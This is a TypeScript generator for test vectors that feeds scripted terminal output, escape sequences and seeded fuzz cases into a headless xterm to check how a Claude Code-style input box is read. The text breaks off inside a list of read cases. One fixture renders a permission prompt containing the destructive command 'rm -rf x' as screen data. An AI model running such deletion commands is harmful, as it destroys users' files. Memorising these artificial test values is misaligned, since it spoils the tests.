/**
 * 쓰다 만 글(ADR-369, #1943)의 벡터 생성기. 기대값은 진짜 `@xterm/headless`+`@xterm/addon-unicode11`(Node `DraftScreen`)과 진짜 `readClaudeInput`·`sanitizePasteText`·`pasteBytes`·
 * `restoreRefusal`·`cleanDraftText`·`readDraftFile`·`writeDraftFile`이 만든다. 손으로 쓰지 않는다. 이 파일은 Node의 함수를 옮겨 적지 않고 그대로 불러 쓴다.
 *
 * - `width`: 모든 코드 포인트(0..0x10FFFF)의 글자 너비를 xterm의 유니코드 6·11 방식으로 읽어 같은 너비가 이어지는 구간으로 줄인 것.
 * - `screen`: 사례마다 출력 조각과 크기 바꾸기를 `DraftScreen`(스크롤백 0·유니코드 11)에 먹이고 `lines()`·`bracketedPaste()`·`isNormalScreen()`·`readClaudeInput(lines)`를 적는다.
 *   출력을 한 덩어리로 먹인 판과 일곱 바이트씩 잘라 먹인 판을 함께 만든다. 크기 바꾸기 앞에서는 앞선 출력이 해석되기를 기다린다(Rust는 도착 순서대로 적용한다).
 * - `fromScrollback`: 화면 꼬리 벡터(`terminal-scrollback-vectors.json`)의 사례를 그대로 `DraftScreen`에 먹인 결과(사례는 그 파일의 순번으로 가리킨다. 거기 있는 사례 약 850개).
 * - `read`: 화면 줄 → `readClaudeInput`. `paste`: 글 → `sanitizePasteText`·`pasteBytes`·`restoreRefusal`.
 * - `seal`: 고정한 열쇠·자리로 실제 파일을 써서 읽어 낸 도장(HMAC) 값과 파일 글. `read`가 아닌 `files`: 파일 내용 → `readDraftFile`의 결과(도장 틀림·종류 틀림·상한 등).
 * - `source`: 원본 `session-terminal-draft.ts`의 sha256. Rust 시험이 지금 파일과 견주어 다르면 이 벡터를 다시 만들라고 멈춘다.
 *
 * 실행(저장소 루트): pnpm exec tsx --tsconfig apps/studio/tsconfig.json crates/jangseung-server/tests/vectors/gen-terminal-draft-vectors.ts
 * 임시 폴더만 쓴다. 진짜 docker·모델·네트워크를 쓰지 않는다.
 */
import { createHash } from 'node:crypto';
import { createRequire } from 'node:module';
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import {
  DraftScreen,
  MAX_DRAFT_CHARS,
  MAX_RESTORE_CHARS,
  cleanDraftText,
  pasteBytes,
  readClaudeInput,
  readDraftFile,
  readScreenInput,
  restoreRefusal,
  sanitizePasteText,
  writeDraftFile,
  type DraftFile,
  type DraftSeal,
} from '../../../../apps/studio/lib/server/session-terminal-draft';

const require = createRequire(import.meta.url);
const { Terminal } = require('@xterm/headless') as typeof import('@xterm/headless');
const { Unicode11Addon } = require('@xterm/addon-unicode11') as { Unicode11Addon: new () => import('@xterm/xterm').ITerminalAddon };

const HERE = import.meta.dirname;
const OUT = process.env.VECTOR_OUT ?? path.join(HERE, 'terminal-draft-vectors.json');
const SOURCE = path.join(HERE, '../../../../apps/studio/lib/server/session-terminal-draft.ts');
const SCROLLBACK_VECTORS = path.join(HERE, 'terminal-scrollback-vectors.json');

// ── 글자 너비(모든 코드 포인트) ──
function widthRuns(version: '6' | '11'): Array<[number, number, number]> {
  const term = new Terminal({ cols: 80, rows: 24, allowProposedApi: true });
  term.loadAddon(new Unicode11Addon());
  term.unicode.activeVersion = version;
  const service = (term as unknown as { _core: { unicodeService: { wcwidth(code: number): number } } })._core.unicodeService;
  const runs: Array<[number, number, number]> = [];
  for (let code = 0; code <= 0x10ffff; code += 1) {
    const width = service.wcwidth(code);
    const last = runs.at(-1);
    if (last && last[2] === width && last[0] + last[1] === code) last[1] += 1;
    else runs.push([code, 1, width]);
  }
  term.dispose();
  return runs;
}

// ── 화면 사례 ──
type Step = { w: string } | { r: [number, number] };
interface Case {
  name: string;
  cols: number;
  rows: number;
  steps: Step[];
}
const E = '\x1b';
const cases: Case[] = [];
const add = (name: string, cols: number, rows: number, ...steps: Array<string | [number, number]>): void => {
  cases.push({ name, cols, rows, steps: steps.map((step) => (typeof step === 'string' ? { w: Buffer.from(step, 'utf8').toString('base64') } : { r: step })) });
};

// 실제 Claude Code 화면의 모양(2026-11-18 기록, session-terminal-draft.test.ts와 같은 줄들)
const RULE = '─'.repeat(100);
const STATUS = ['  [Fable 5.2 | Max] │ vf3-046c7e8c git:(b-studio/vf3-046c7e8c*)', '  Context █░░░░░░░░░ 7% │ Usage █░░░░░░░░░ 7% (resets in 4h 39m)', '  ⏵⏵ auto mode on (shift+tab to cycle)'];
const ANSWER = ['  ⎿  Stop says: [jangseung] 검증 통과 — 체크포인트 39087c4', '', '✻ Crunched for 41s · done 6:11 PM', ''];
const DRAFT = 'README.md의 첫 줄만 읽어서 알려 줘. 아무것도 고치지 마.';
const screenOf = (box: string[], above = ANSWER, below = STATUS): string => `${E}[2J${E}[H${[...above, RULE, ...box, RULE, ...below].join('\r\n')}`;
const PASTE_ON = `${E}[?2004h`;

add('빈 입력창', 100, 14, PASTE_ON, screenOf(['❯']));
add('빈 입력창 뒤 공백', 100, 14, PASTE_ON, screenOf(['❯ ']));
add('글이 있는 입력창', 100, 14, PASTE_ON, screenOf([`❯ ${DRAFT}`]));
add('붙여 넣기를 받지 않는 입력창', 100, 14, screenOf(['❯']));
add('붙여 넣기 모드를 켰다 끔', 100, 14, PASTE_ON, `${E}[?2004l`, screenOf(['❯']));
add('부드러운 초기화가 붙여 넣기 모드를 끔', 100, 14, PASTE_ON, `${E}[!p`, screenOf(['❯']));
add('전체 초기화가 붙여 넣기 모드를 끔', 100, 14, PASTE_ON, `${E}c`, screenOf(['❯']));
add('흐린 자리 표시 문구는 글이 아니다', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2mTry "fix lint errors"${E}[22m`]));
add('흐림을 SGR 0으로 끔', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2mTry${E}[0m real`]));
add('흐림을 SGR 22로 끔', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2mTry${E}[22m real`]));
add('SGR 1;2 굵고 흐림', 100, 14, PASTE_ON, screenOf([`❯ ${E}[1;2mfaint bold${E}[0m`]));
add('색 안의 2는 흐림이 아니다 38;5;2', 100, 14, PASTE_ON, screenOf([`❯ ${E}[38;5;2mgreen${E}[0m`]));
add('색 안의 2는 흐림이 아니다 38;2;2;2;2', 100, 14, PASTE_ON, screenOf([`❯ ${E}[38;2;2;2;2mgreen${E}[0m`]));
add('색 안의 2는 흐림이 아니다 48;2;1;2;3 뒤 흐림', 100, 14, PASTE_ON, screenOf([`❯ ${E}[48;2;1;2;3;2mx${E}[0m y`]));
add('콜론 색 38:2::1:2:3', 100, 14, PASTE_ON, screenOf([`❯ ${E}[38:2::1:2:3mx${E}[0m`]));
add('콜론 색 뒤 흐림', 100, 14, PASTE_ON, screenOf([`❯ ${E}[38:5:2;2mx${E}[0m`]));
add('색이 모자란 38 뒤 2', 100, 14, PASTE_ON, screenOf([`❯ ${E}[38;2mx${E}[0m`]));
add('색이 모자란 38;5 뒤 2', 100, 14, PASTE_ON, screenOf([`❯ ${E}[38;5;2;2mx${E}[0m y`]));
add('밑줄 4:3 안의 2', 100, 14, PASTE_ON, screenOf([`❯ ${E}[4:3mx${E}[0m`]));
add('SGR 58 밑줄 색', 100, 14, PASTE_ON, screenOf([`❯ ${E}[58;2;1;2;3;2mx${E}[0m y`]));
add('빈 SGR은 되돌림', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2mdim${E}[m plain`]));
add('흐림이 줄바꿈 뒤에도 이어짐', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2m첫 줄`, '  둘째 줄']));
add('흐림을 DECSC로 저장·복원', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2m${E}7${E}[0mplain${E}8dim`]));
add('흐림을 CSI s·u로 저장·복원', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2m${E}[s${E}[0mplain${E}[udim`]));
add('흐림이 지우기 뒤 칸에는 없다', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2m${E}[3Kx`]));
add('흐림 위에 덮어쓴 글', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2mdim${E}[0m${E}[3Dxyz`]));
add('흐린 글 ICH', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2mabc${E}[0m${E}[4G${E}[2@Z`]));
add('흐림 DECALN', 8, 3, `${E}[2m${E}#8`);
add('부드러운 초기화가 흐림을 끔', 100, 14, PASTE_ON, screenOf([`❯ ${E}[2m${E}[!pplain`]));
add('두 줄 입력창', 100, 14, PASTE_ON, screenOf(['❯ 첫 줄', '  둘째 줄']));
add('들여쓰지 않은 줄', 100, 14, PASTE_ON, screenOf(['❯ 첫 줄', '들여쓰지 않은 줄']));
add('빈 줄이 낀 입력창', 100, 14, PASTE_ON, screenOf(['❯ 첫 줄', '', '  셋째 줄']));
add('번호 선택지', 100, 14, PASTE_ON, screenOf(['❯ 1. Yes', '  2. No']));
add('번호 선택지 괄호', 100, 14, PASTE_ON, screenOf(['❯ 2) 둘째']));
add('숫자로 시작하지만 선택지가 아님', 100, 14, PASTE_ON, screenOf(['❯ 2024년 계획']));
add('위 가로줄이 모자람(9칸)', 100, 14, PASTE_ON, `${E}[2J${E}[H${'─'.repeat(9)}\r\n❯ x\r\n${RULE}\r\n  status`);
add('가로줄 10칸', 100, 14, PASTE_ON, `${E}[2J${E}[H${'─'.repeat(10)}\r\n❯ x\r\n${'─'.repeat(10)}\r\n  status`);
add('가로줄 양옆 공백', 100, 14, PASTE_ON, `${E}[2J${E}[H  ${RULE}  \r\n❯ x\r\n ${RULE}\r\n  status`);
add('가로줄 하나뿐', 100, 14, PASTE_ON, `${E}[2J${E}[H${RULE}\r\n❯ x\r\n  status`);
add('가로줄 사이가 비어 있음', 100, 14, PASTE_ON, `${E}[2J${E}[H${RULE}\r\n${RULE}\r\n  status`);
add('가로줄 아래 상태 줄 8개', 100, 20, PASTE_ON, screenOf(['❯ x'], ANSWER, Array.from({ length: 8 }, (_, i) => `  s${i}`)));
add('가로줄 아래 상태 줄 9개', 100, 20, PASTE_ON, screenOf(['❯ x'], ANSWER, Array.from({ length: 9 }, (_, i) => `  s${i}`)));
add('입력창 40줄', 100, 60, PASTE_ON, screenOf(['❯ l0', ...Array.from({ length: 39 }, (_, i) => `  l${i + 1}`)], [], STATUS));
add('입력창 41줄', 100, 60, PASTE_ON, screenOf(['❯ l0', ...Array.from({ length: 40 }, (_, i) => `  l${i + 1}`)], [], STATUS));
add('앞 대화에 같은 모양이 있음', 100, 24, PASTE_ON, `${E}[2J${E}[H${[RULE, '❯ 옛 글', RULE, '  상태', ...ANSWER, RULE, `❯ ${DRAFT}`, RULE, ...STATUS].join('\r\n')}`);
add('입력창이 아래 가로줄 없이 잘림', 100, 8, PASTE_ON, `${E}[2J${E}[H${[RULE, `❯ ${DRAFT}`].join('\r\n')}`);
add('글이 상한(20000자) 딱 맞음', 400, 200, PASTE_ON, screenOf(['❯ ' + 'a'.repeat(398), ...Array.from({ length: 49 }, () => '  ' + 'a'.repeat(398)), '  ' + 'a'.repeat(20000 - 398 * 50)].slice(0, 41), [], STATUS));
add('글이 상한(20000자)을 넘음', 400, 200, PASTE_ON, screenOf(['❯ ' + 'a'.repeat(398), ...Array.from({ length: 39 }, () => '  ' + 'a'.repeat(398))], [], STATUS));
add('한글 입력창', 100, 14, PASTE_ON, screenOf(['❯ 한글로 쓴 입력 글 가나다라마바사']));
add('한글이 줄 끝에 걸림', 24, 14, PASTE_ON, screenOf(['❯ 가나다라마바사아자차카타파하']));
add('이모지(유니코드 11에서만 넓음)', 100, 14, PASTE_ON, screenOf(['❯ 완료 😀 🎉 끝']));
add('이모지 줄 끝 맞춤', 14, 14, PASTE_ON, `${E}[2J${E}[H${'─'.repeat(14)}\r\n❯ 😀😀😀😀😀😀\r\n${'─'.repeat(14)}\r\n  s`);
add('BMP 이모지 ⌚✅', 100, 14, PASTE_ON, screenOf(['❯ ⌚ ✅ ⚡ ❌ ✨']));
add('전각·결합 문자', 100, 14, PASTE_ON, screenOf(['❯ ＡＢＣ é 가゙ x́']));
add('ZWJ 이모지·국기', 100, 14, PASTE_ON, screenOf(['❯ 👨‍👩‍👧 🇰🇷 ❤️ ✌️']));
add('넓은 글자가 칸 끝에서 줄바꿈', 11, 8, PASTE_ON, `${E}[2J${E}[H${'─'.repeat(11)}\r\n❯ ab가나다라마바\r\n${'─'.repeat(11)}\r\n  s`);
add('대체 화면이면 일반 화면이 아니다', 100, 14, PASTE_ON, screenOf(['❯ x']), `${E}[?1049h전체 화면 UI`);
add('대체 화면에서 돌아옴', 100, 14, PASTE_ON, screenOf(['❯ x']), `${E}[?1049h전체 화면 UI${E}[?1049l`);
add('대체 화면 47', 100, 14, PASTE_ON, screenOf(['❯']), `${E}[?47hALT`);
// Claude Code 전체 화면 모드(`tui: fullscreen`, #1955): 대체 화면에서는 위아래 가로줄이 터미널 너비를 꽉 채울 때만 입력창으로 읽는다(지킴이의 읽기 `readScreenInput`)
const ALT = `${E}[?1049h`;
add('전체 화면 claude 입력창(가로줄이 너비를 채움)', 100, 14, PASTE_ON, ALT, screenOf([`❯ ${DRAFT}`]));
add('전체 화면 claude 두 줄 입력창', 100, 14, PASTE_ON, ALT, screenOf(['❯ 첫 줄', '  둘째 줄']));
add('전체 화면 빈 입력창(흐린 안내)', 100, 14, PASTE_ON, ALT, screenOf([`❯ ${E}[2mTry "edit <filepath> to…"${E}[0m`]));
add('전체 화면 번호 선택지', 100, 14, PASTE_ON, ALT, screenOf(['❯ 1. Yes', '  2. No']));
add('전체 화면 가로줄이 너비보다 한 칸 짧음', 100, 14, PASTE_ON, ALT, `${E}[2J${E}[H${[...ANSWER, '─'.repeat(99), `❯ ${DRAFT}`, '─'.repeat(99), ...STATUS].join('\r\n')}`);
add('전체 화면 아래 가로줄만 너비를 채움', 100, 14, PASTE_ON, ALT, `${E}[2J${E}[H${[...ANSWER, '─'.repeat(40), `❯ ${DRAFT}`, RULE, ...STATUS].join('\r\n')}`);
add('전체 화면 가로줄 앞에 공백', 100, 14, PASTE_ON, ALT, `${E}[2J${E}[H${[...ANSWER, ` ${'─'.repeat(99)}`, `❯ ${DRAFT}`, ` ${'─'.repeat(99)}`, ...STATUS].join('\r\n')}`);
add('전체 화면 크기를 늘린 뒤(다시 그리기 전)', 100, 14, PASTE_ON, ALT, screenOf([`❯ ${DRAFT}`]), [120, 14]);
add('전체 화면 크기를 줄인 뒤', 100, 14, PASTE_ON, ALT, screenOf([`❯ ${DRAFT}`]), [60, 10]);
add('전체 화면 크기를 바꾸고 다시 그림', 100, 14, PASTE_ON, ALT, screenOf([`❯ ${DRAFT}`]), [120, 14], `${E}[2J${E}[H${[...ANSWER, '─'.repeat(120), `❯ ${DRAFT}`, '─'.repeat(120), ...STATUS].join('\r\n')}`);
add('전체 화면에서 돌아온 뒤 짧은 가로줄', 100, 14, PASTE_ON, ALT, screenOf(['❯ x']), `${E}[?1049l`, `${E}[2J${E}[H${['─'.repeat(40), '❯ 일반 화면', '─'.repeat(40), '  s'].join('\r\n')}`);
// claude v2.1.352는 입력창 첫 줄을 `❯` + 줄바꿈 없는 공백(U+00A0) + 글로 그린다(2026-12-19 #1806 실측). 보통 공백과 같게 읽는다
const NB = '\u00a0';
add('NBSP 입력창', 100, 14, PASTE_ON, screenOf([`❯${NB}${DRAFT}`]));
add('NBSP 두 줄 입력창', 100, 14, PASTE_ON, screenOf([`❯${NB}첫 줄`, '  둘째 줄']));
add('NBSP 뒤 흐린 안내', 100, 14, PASTE_ON, screenOf([`❯${NB}${E}[2mTry "fix lint errors"${E}[22m`]));
add('NBSP 번호 선택지', 100, 14, PASTE_ON, screenOf([`❯${NB}1. Yes`, '  2. No']));
add('NBSP 두 개', 100, 14, PASTE_ON, screenOf([`❯${NB}${NB}글`]));
add('전체 화면 NBSP 입력창', 100, 14, PASTE_ON, ALT, screenOf([`❯${NB}${DRAFT}`]));
add('전체 화면 NBSP 두 줄 입력창', 100, 14, PASTE_ON, ALT, screenOf([`❯${NB}첫째 줄 사과`, '  둘째 줄 포도', '  셋째 줄 키위']));
add('전체 화면 NBSP 가로줄이 한 칸 짧음', 100, 14, PASTE_ON, ALT, `${E}[2J${E}[H${[...ANSWER, '─'.repeat(99), `❯${NB}${DRAFT}`, '─'.repeat(99), ...STATUS].join('\r\n')}`);
add('크기를 줄인 뒤', 100, 14, PASTE_ON, screenOf([`❯ ${DRAFT}`]), [60, 10]);
add('크기를 늘린 뒤', 60, 10, PASTE_ON, screenOf([`❯ ${DRAFT}`], [], STATUS), [100, 14]);
add('크기 바꾸기 뒤 다시 그림', 100, 14, PASTE_ON, screenOf([`❯ ${DRAFT}`]), [70, 14], screenOf([`❯ ${DRAFT}`]));
add('화면보다 많은 줄(스크롤백 0)', 60, 6, PASTE_ON, `${Array.from({ length: 30 }, (_, i) => `line ${i}`).join('\r\n')}\r\n${RULE.slice(0, 40)}\r\n❯ x\r\n${RULE.slice(0, 40)}\r\n  s`);
add('입력창 글 뒤에 커서 반전 칸', 100, 14, PASTE_ON, screenOf([`❯ ${E}[1m${DRAFT}${E}[7m ${E}[0m`]));
add('Ink형 다시 그리기', 100, 14, PASTE_ON, screenOf([`❯ 처음`]), `${E}[5A${E}[2K${E}[1B${E}[2K${E}[G❯ 다시`);
add('커서를 입력창 글 앞으로 옮겨 덮어쓰기', 100, 14, PASTE_ON, screenOf([`❯ abcdef`]), `${E}[7;3Hxy`);
add('빈 화면', 100, 14, '');
add('쉘 프롬프트', 100, 14, '$ ls\r\na.txt\r\n$ ');
add('권한 묻는 창', 100, 20, PASTE_ON, `${E}[2J${E}[H${[RULE, ' Bash command', '   rm -rf x', ' Do you want to proceed?', ' ❯ 1. Yes', '   2. No', RULE, '  esc to cancel'].join('\r\n')}`);
add('줄 끝 공백 다듬기', 100, 14, PASTE_ON, screenOf([`❯ 글   `, '  이어   ']));
add('탭 문자', 100, 14, PASTE_ON, screenOf([`❯ a\tb`]));
add('NBSP와 보이지 않는 공백', 100, 14, PASTE_ON, screenOf([`❯ a 　​b `]));
add('가로줄 아래 줄이 없음', 100, 14, PASTE_ON, `${E}[2J${E}[H${[RULE, '❯ x', RULE].join('\r\n')}`);

// ── 무작위 사례(고정된 씨앗이라 늘 같다) ──
let seed = 20261219;
const rand = (n: number): number => {
  seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0;
  return Math.floor((seed / 0x100000000) * n);
};
const pick = <T,>(items: readonly T[]): T => items[rand(items.length)]!;
const num = (max: number): string => (rand(4) === 0 ? '' : String(rand(max) + (rand(6) === 0 ? 0 : 1)));
const words = ['hello', 'world', 'abc', '한글', '가나다', '😀', '🎉', '⌚', '✅', '❤️', 'é', '가゙', 'ＡＢ', '─────────────', '❯ ', '❯', '  ', '​', '漢字', 'x', ' '];
const sgrs = ['\x1b[2m', '\x1b[22m', '\x1b[0m', '\x1b[m', '\x1b[1m', '\x1b[1;2m', '\x1b[2;1m', '\x1b[38;5;2m', '\x1b[38;2;2;2;2m', '\x1b[38:2::2:2:2m', '\x1b[48;5;2;2m', '\x1b[2;38;5;2;22m', '\x1b[2;38;2;1m', '\x1b[58;2;2;2;2;2m', '\x1b[4:2m', '\x1b[7m', '\x1b[31;2m', '\x1b[22;2m', '\x1b[38m', '\x1b[48;5m', '\x1b[2;;2m', '\x1b[;2m'];
const motion = ['A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'f', 'd', 'e', 'a', '`'];
const edit = ['J', 'K', 'L', 'M', 'P', 'X', '@', 'S', 'T', 'I', 'Z', 'b'];
const escapes = ['\x1b7', '\x1b8', '\x1bD', '\x1bE', '\x1bM', '\x1b[s', '\x1b[u', '\x1b[?7l', '\x1b[?7h', '\x1b[4h', '\x1b[4l', '\x1b[?2004h', '\x1b[?2004l', '\x1b[?1049h', '\x1b[?1049l', '\x1b[?47h', '\x1b[?47l', '\x1b(0', '\x1b(B', '\x1b[!p', '\x1bc', '\x1b#8', '\x1b[?25l', '\x1b]0;t\x07', '\x1b[1;1r', '\x1b[r'];
const controls = ['\r\n', '\r\n', '\n', '\r', '\b', '\t', '\r\n'];
function fuzzSteps(): Array<string | [number, number]> {
  const steps: Array<string | [number, number]> = [];
  let pending = '';
  const total = 20 + rand(70);
  for (let i = 0; i < total; i += 1) {
    const roll = rand(24);
    if (roll < 6) pending += pick(words);
    else if (roll < 9) pending += pick(controls);
    else if (roll < 12) pending += `\x1b[${num(8)}${rand(5) === 0 ? `;${num(30)}` : ''}${pick(motion)}`;
    else if (roll < 14) pending += `\x1b[${num(6)}${pick(edit)}`;
    else if (roll < 18) pending += pick(sgrs);
    else if (roll < 20) pending += `\x1b[${num(8)};${num(12)}r`;
    else if (roll < 23) pending += pick(escapes);
    else {
      steps.push(pending);
      pending = '';
      steps.push([2 + rand(28), 1 + rand(12)]);
    }
  }
  steps.push(pending);
  return steps.filter((step) => step !== '');
}
for (let index = 0; index < 400; index += 1) add(`무작위 ${index + 1}`, 4 + rand(24), 2 + rand(10), ...fuzzSteps());

// 입력창 모양이 섞인 무작위(읽기까지 견준다)
const boxWords = ['hello', '한글', '😀', 'a b c', 'x'.repeat(30), '⌚', '  '];
for (let index = 0; index < 150; index += 1) {
  const cols = 20 + rand(60);
  const body = Array.from({ length: 1 + rand(4) }, (_, i) => `${i === 0 ? '❯ ' : '  '}${pick(boxWords)}${rand(3) === 0 ? `${pick(sgrs)}${pick(boxWords)}${pick(sgrs)}` : ''}`);
  const ruleLen = rand(8) === 0 ? 5 + rand(10) : 10 + rand(cols - 10);
  const rule = '─'.repeat(ruleLen);
  const paste = rand(4) === 0 ? '' : PASTE_ON;
  const rows = 6 + rand(10);
  const steps: Array<string | [number, number]> = [paste, `${E}[2J${E}[H${[...(rand(2) === 0 ? ['out'] : []), rule, ...body, rule, ...(rand(3) === 0 ? [] : ['  status'])].join('\r\n')}`];
  if (rand(5) === 0) steps.push([10 + rand(70), 3 + rand(12)]);
  add(`입력창 무작위 ${index + 1}`, cols, rows, ...steps.filter((step) => step !== ''));
}
// 전체 화면(대체 화면)의 무작위 입력창: 가로줄이 너비를 채우거나 한두 칸 모자라거나, 위아래가 다르다(#1955)
for (let index = 0; index < 60; index += 1) {
  const cols = 20 + rand(60);
  const body = Array.from({ length: 1 + rand(3) }, (_, i) => `${i === 0 ? '❯ ' : '  '}${pick(boxWords)}`);
  const lenOf = (): number => (rand(2) === 0 ? cols : cols - 1 - rand(3));
  const rows = 6 + rand(10);
  const steps: Array<string | [number, number]> = [PASTE_ON, ALT, `${E}[2J${E}[H${[...(rand(2) === 0 ? ['out'] : []), '─'.repeat(lenOf()), ...body, '─'.repeat(lenOf()), ...(rand(3) === 0 ? [] : ['  status'])].join('\r\n')}`];
  if (rand(5) === 0) steps.push([10 + rand(70), 3 + rand(12)]);
  add(`전체 화면 입력창 무작위 ${index + 1}`, cols, rows, ...steps);
}

// `❯` 뒤가 보통 공백이거나 NBSP인 무작위 입력창(일반 화면·전체 화면, #1806 실측)
for (let index = 0; index < 60; index += 1) {
  const cols = 20 + rand(60);
  const alt = rand(2) === 0;
  const body = Array.from({ length: 1 + rand(3) }, (_, i) => `${i === 0 ? `❯${pick([' ', NB, `${NB}${NB}`, ''])}` : '  '}${pick(boxWords)}`);
  const ruleLen = alt ? (rand(3) === 0 ? cols - 1 : cols) : 10 + rand(cols - 10);
  const rows = 6 + rand(10);
  const steps: Array<string | [number, number]> = [PASTE_ON, ...(alt ? [ALT] : []), `${E}[2J${E}[H${[...(rand(2) === 0 ? ['out'] : []), '─'.repeat(ruleLen), ...body, '─'.repeat(ruleLen), ...(rand(3) === 0 ? [] : ['  status'])].join('\r\n')}`];
  add(`NBSP 입력창 무작위 ${index + 1}`, cols, rows, ...steps);
}

// ── 만들기 ──
interface Expected {
  lines: string[];
  bracketed: boolean;
  normal: boolean;
  read: ReturnType<typeof readClaudeInput>;
  /** 지킴이가 실제로 쓰는 읽기(일반 화면·전체 화면을 가른다, #1955) */
  input: ReturnType<typeof readScreenInput>;
}

// 진짜 xterm은 스크롤백 0에서 스크롤 영역·크기 바꾸기가 섞이면 해석 중 던지는 일이 있다(`lineFeed`가 없는 줄에 `isWrapped`를 씀).
// 타이머 안에서 던지므로 잡히지 않는다. 그런 사례는 기대값을 만들 수 없어 뺀다(Rust는 같은 입력에서 패닉하지 않는 것만 따로 시험한다)
let crashed: string | undefined;
let dropped = 0;
process.on('uncaughtException', (error) => {
  if (!/isWrapped/.test(error.message)) throw error;
  crashed = error.message;
});
async function run(spec: Case, chunk: number | undefined): Promise<Expected | undefined> {
  crashed = undefined;
  const result = await Promise.race([runInner(spec, chunk), new Promise<'timeout'>((resolve) => setTimeout(() => resolve('timeout'), 1500))]);
  if (result === 'timeout' || crashed !== undefined) {
    dropped += 1;
    return undefined;
  }
  return result;
}

async function runInner(spec: Case, chunk: number | undefined): Promise<Expected | undefined> {
  const screen = new DraftScreen({ cols: spec.cols, rows: spec.rows });
  for (const step of spec.steps) {
    if ('r' in step) {
      await screen.flush();
      screen.resize({ cols: step.r[0], rows: step.r[1] });
      continue;
    }
    const bytes = Buffer.from(step.w, 'base64');
    if (chunk === undefined) screen.write(bytes);
    else for (let at = 0; at < bytes.length; at += chunk) screen.write(bytes.subarray(at, at + chunk));
  }
  const lines = await Promise.race([screen.lines(), new Promise<undefined>((resolve) => setTimeout(() => resolve(undefined), 400))]);
  if (crashed !== undefined || lines === undefined) {
    dropped += 1;
    return undefined;
  }
  const expected: Expected = { lines, bracketed: screen.bracketedPaste(), normal: screen.isNormalScreen(), read: readClaudeInput(lines), input: readScreenInput(lines, screen.isNormalScreen(), screen.cols) };
  screen.dispose();
  return expected;
}

const screen: Array<Case & { expected: Expected; chunk?: number }> = [];
const crashedCases: Case[] = [];
for (const spec of cases) {
  const whole = await run(spec, undefined);
  if (whole === undefined) {
    crashedCases.push(spec);
    continue;
  }
  screen.push({ ...spec, expected: whole });
  const total = spec.steps.reduce((sum, step) => sum + ('w' in step ? step.w.length : 0), 0);
  const parts = total < 4000 ? await run(spec, 7) : undefined;
  if (parts) screen.push({ ...spec, name: `${spec.name}·조각`, chunk: 7, expected: parts });
}

// 화면 꼬리 벡터의 사례를 그대로 먹인다(사례는 순번으로 가리킨다)
const scrollbackCases = (JSON.parse(readFileSync(SCROLLBACK_VECTORS, 'utf8')) as { screen: Array<Case & { chunk?: number }> }).screen;
const fromScrollback: Array<{ index: number; expected: { lines: string[]; bracketed: boolean; normal: boolean } }> = [];
for (const [index, spec] of scrollbackCases.entries()) {
  const expected = await run(spec, spec.chunk);
  if (expected === undefined) continue;
  fromScrollback.push({ index, expected: { lines: expected.lines, bracketed: expected.bracketed, normal: expected.normal } });
}

// ── read ──
const real = (box: string[]): string[] => [...ANSWER, RULE, ...box, RULE, ...STATUS];
const readInputs: Array<{ name: string; lines: string[] }> = [
  { name: '실제 화면의 글', lines: real([`❯ ${DRAFT}`]) },
  { name: '빈 입력창', lines: real(['❯']) },
  { name: '빈 입력창 뒤 공백', lines: real(['❯ ']) },
  { name: '가로줄 없음', lines: [`❯ ${DRAFT}`, ...STATUS] },
  { name: '쉘', lines: ['$ ls', 'a.txt'] },
  { name: '위 가로줄 바로 아래가 ❯가 아님', lines: real([`> ${DRAFT}`]) },
  { name: '들여쓴 글만', lines: real(['  글만 있다']) },
  { name: '선택지', lines: real(['❯ 1. Yes']) },
  { name: '선택지 괄호', lines: real(['❯ 3) 셋']) },
  { name: '선택지 탭', lines: real(['❯ 3.\t셋']) },
  { name: '선택지 NBSP', lines: real(['❯ 3. 셋']) },
  { name: '선택지 점 뒤에 글자', lines: real(['❯ 3.x']) },
  { name: '아래에 줄이 많음', lines: [RULE, `❯ ${DRAFT}`, RULE, ...Array.from({ length: 12 }, (_, i) => `줄 ${i}`)] },
  { name: '아래 줄 8개', lines: [RULE, '❯ x', RULE, ...Array.from({ length: 8 }, (_, i) => `줄 ${i}`)] },
  { name: '아래 줄 9개', lines: [RULE, '❯ x', RULE, ...Array.from({ length: 9 }, (_, i) => `줄 ${i}`)] },
  { name: '큰 화면의 빈 아래', lines: [...real([`❯ ${DRAFT}`]), ...Array.from({ length: 30 }, () => '')] },
  { name: '빈 줄이 공백뿐', lines: [...real([`❯ ${DRAFT}`]), '   ', ' ', '　'] },
  { name: '두 줄', lines: real(['❯ 첫 줄', '  둘째 줄']) },
  { name: '들여쓰지 않은 줄', lines: real(['❯ 첫 줄', '들여쓰지 않은 줄']) },
  { name: '한 칸만 들여쓴 줄', lines: real(['❯ 첫 줄', ' 한 칸']) },
  { name: '빈 줄이 낀 글', lines: real(['❯ 첫 줄', '', '  셋째']) },
  { name: '끝에 빈 줄', lines: real(['❯ 첫 줄', '', '']) },
  { name: '공백뿐인 줄은 빈 줄', lines: real(['❯ 첫 줄', '   ', '  셋째']) },
  { name: '들여쓴 공백 줄', lines: real(['❯ 첫 줄', '    ', '  셋째']) },
  { name: '줄 끝 공백', lines: real(['❯ 글   ', '  이어   ']) },
  { name: '글이 상한 딱', lines: real([`❯ ${'가'.repeat(MAX_DRAFT_CHARS)}`]) },
  { name: '글이 상한 +1', lines: real([`❯ ${'가'.repeat(MAX_DRAFT_CHARS + 1)}`]) },
  { name: '이모지로 상한 +1', lines: real([`❯ ${'😀'.repeat(MAX_DRAFT_CHARS + 1)}`]) },
  { name: '이모지로 상한 딱', lines: real([`❯ ${'😀'.repeat(MAX_DRAFT_CHARS)}`]) },
  { name: '마지막 쌍', lines: [RULE, '❯ 옛 글', RULE, '  상태', ...real([`❯ ${DRAFT}`])] },
  { name: '마지막 쌍이 입력창이 아니면 앞의 쌍을 쓴다', lines: [RULE, '❯ 앞 글', RULE, '  상태', RULE, '설명', RULE, '  끝'] },
